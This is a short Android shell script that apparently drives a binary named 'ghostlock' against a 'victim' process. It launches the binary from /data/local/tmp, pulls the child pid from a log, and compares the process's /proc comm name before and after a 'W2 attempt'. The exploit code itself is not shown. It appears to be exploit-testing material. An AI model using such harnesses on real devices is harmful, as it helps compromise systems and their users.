#!/system/bin/sh
cd /data/local/tmp || exit 9
chmod 755 ghostlock
rm -f p4.log
./ghostlock --load-prebuilt-profile ./profileN.bin > p4.log 2>&1 &
sleep 6
pid=$(sed -n 's/.*child_pid=\([0-9]*\).*/\1/p' p4.log | head -1)
echo "victim=$pid"
echo "--- comm now:"; cat /proc/$pid/comm 2>/dev/null | od -c | head -2
sleep 7
echo "--- comm after W2 attempt 1:"; cat /proc/$pid/comm 2>/dev/null | od -c | head -2
echo "--- log tail:"; tail -5 p4.log | cat -v | sed 's/\^\[\[[0-9]*m//g'
echo "--- uptime:"; cat /proc/uptime
